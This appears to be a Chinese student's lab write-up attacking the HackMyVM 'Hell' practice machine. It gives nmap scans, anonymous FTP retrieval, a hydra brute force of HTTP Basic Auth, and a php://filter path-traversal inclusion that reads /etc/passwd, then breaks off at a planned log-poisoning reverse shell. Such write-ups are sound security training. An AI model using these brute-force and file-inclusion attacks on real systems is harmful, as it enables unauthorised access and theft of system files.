# 网络攻防实战 Lab10 Writeup

!!! quote "使用的靶机为 HackMyVM-Hell"

!!! success "尾杀级别的"

## 渗透目的

获得尽可能多的 Flag

## 具体操作

### 信息收集

启动 VirtualBox 中的 Kali 攻击机与靶机，网络采用 NAT 连接

靶机需要进行 `run` 指令激活，密码为 `run`，进入后进行 `sudo run`

`ifconfig` 获取攻击机的 ip 为 `10.0.2.15`，使用 `nmap` 扫描 ip：

```
> nmap -sn 10.0.2.0/24
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-15 03:29 -0500
Nmap scan report for 10.0.2.1
Host is up (0.00036s latency).
MAC Address: 52:54:00:12:35:00 (QEMU virtual NIC)
Nmap scan report for 10.0.2.2
Host is up (0.00016s latency).
MAC Address: 08:00:27:42:69:F9 (Oracle VirtualBox virtual NIC)
Nmap scan report for 10.0.2.4
Host is up (0.00067s latency).
MAC Address: 08:00:27:64:62:7E (Oracle VirtualBox virtual NIC)
Nmap scan report for 10.0.2.15
Host is up.
Nmap done: 256 IP addresses (4 hosts up) scanned in 3.24 seconds
```

考虑靶机 ip 为 `10.0.2.4`，继续扫描端口 `nmap -p- -sV -sC 10.0.2.4`，看看有哪些服务项

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-15 03:31 -0500
Nmap scan report for 10.0.2.4
Host is up (0.00062s latency).
Not shown: 65532 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:10.0.2.15
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 0        0             256 Feb 16  2023 flag.txt
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 84:9f:33:ed:c5:e2:11:ff:20:7d:0e:d5:31:1a:f0:08 (ECDSA)
|_  256 b8:bc:0e:e3:84:af:21:ee:fb:cc:93:41:7d:9b:54:75 (ED25519)
80/tcp open  http    Apache httpd 2.4.52
| http-auth: 
| HTTP/1.1 401 Unauthorized\x0D
|_  Basic realm=Restricted Content
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: 401 Unauthorized
MAC Address: 08:00:27:64:62:7E (Oracle VirtualBox virtual NIC)
Service Info: Host: 172.17.0.2; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 32.91 seconds
```

一个支持 Anonymous 访问的 FTP 服务，一个 SSH 服务，一个 HTTP Apache 服务

### FTP 服务

可以匿名访问，用 wget 递归下载

```shell
> wget -r ftp://10.0.2.4
--2026-12-15 03:39:44--  ftp://10.0.2.4/
           => ‘10.0.2.4/.listing’
Connecting to 10.0.2.4:21... connected.
Logging in as anonymous ... Logged in!
==> SYST ... done.    ==> PWD ... done.
==> TYPE I ... done.  ==> CWD not needed.
==> PASV ... done.    ==> LIST ... done.

10.0.2.4/.listing              [ <=>                                    ]     250  --.-KB/s    in 0s      

2026-12-15 03:39:44 (39.3 MB/s) - ‘10.0.2.4/.listing’ saved [250]

Removed ‘10.0.2.4/.listing’.
--2026-12-15 03:39:44--  ftp://10.0.2.4/.passwd
           => ‘10.0.2.4/.passwd’
==> CWD not required.
==> PASV ... done.    ==> RETR .passwd ... done.
Length: 34

10.0.2.4/.passwd           100%[=======================================>]      34  --.-KB/s    in 0.001s  

2026-12-15 03:39:44 (22.6 KB/s) - ‘10.0.2.4/.passwd’ saved [34]

--2026-12-15 03:39:44--  ftp://10.0.2.4/flag.txt
           => ‘10.0.2.4/flag.txt’
==> CWD not required.
==> PASV ... done.    ==> RETR flag.txt ... done.
Length: 256

10.0.2.4/flag.txt          100%[=======================================>]     256  --.-KB/s    in 0s      

2026-12-15 03:39:44 (83.7 MB/s) - ‘10.0.2.4/flag.txt’ saved [256]

FINISHED --2026-12-15 03:39:44--
Total wall clock time: 0.04s
Downloaded: 2 files, 290 in 0.001s (191 KB/s)
```

得到一个 `flag.txt` 和 `.passwd`

```title="flag.txt"

▄▀█ █▄ █ █▀█ █▄ █ █▄█ █▀▄▀█ █▀█ █ █ █▀
█▀█ █ ▀█ █▄█ █ ▀█  █  █ ▀ █ █▄█ █▄█ ▄█

Flag 1: HELL{4N0NYM0U5_15_7H3_B357_U53R}
```

```title=".passwd"
The password is: webserver2023!
```

好像没有别的东西了

### HTTP 服务

dirb 发现全部返回 401 Unauthorized，手动打开后发现是 HTTP Basic Authentication

![image-20261215165317313](images/image-20261215165317313.png)

找个密码本爆破下账号 `hydra -L xato-net-10-million-usernames-dup.txt -p webserver2023! 10.0.2.4 http-get /`，睡一觉之后得到账户名 `beilul`

登录后得到 Flag2

```
Flag 2: HELL{BRUT3_F0RC3_M4Y_B3_4N_0P710N}
```

![image-20261215173213338](images/image-20261215173213338.png)

哇哦是 php 页面，后面的 profile 感觉有绕过可能。发现似乎只要参数里面带了 `/` `..` 之类的绕过值就会显示 `Atack detected`

![image-20261215173430697](images/image-20261215173430697.png)

URL 编码绕过没奏效，考虑 php filter 去绕过：先用 `http://10.0.2.4/index.php?profile=php://filter/convert.base64-encode/resource=index.php` 去读一下源码

```php title="index.php"
// HTML 略

<?php
    $file = isset($_GET['profile']) ? $_GET['profile'] : 's4vitar.html';

    if (substr($file, 0, 1) !== "/" && substr($file, 0, 2) !== ".." && substr($file, 0,2) !== "./" ) {
        include($file);
    }

    else echo "<h1>Atack detected</h1>";

?>

```

哇哦居然只有 profile 的开头不能是 `./` `..` `/`，后面无所谓

同时确认 php filter 可用。试试路径穿越

```title="http://10.0.2.4/index.php?profile=php://filter/convert.base64-encode/resource=../../../../../../../../../../etc/passwd"
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/bin/bash
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin

```

注意到 www-data 存在 /bin/bash，并且这里能路径穿越，考虑日志投毒进行反弹 shell
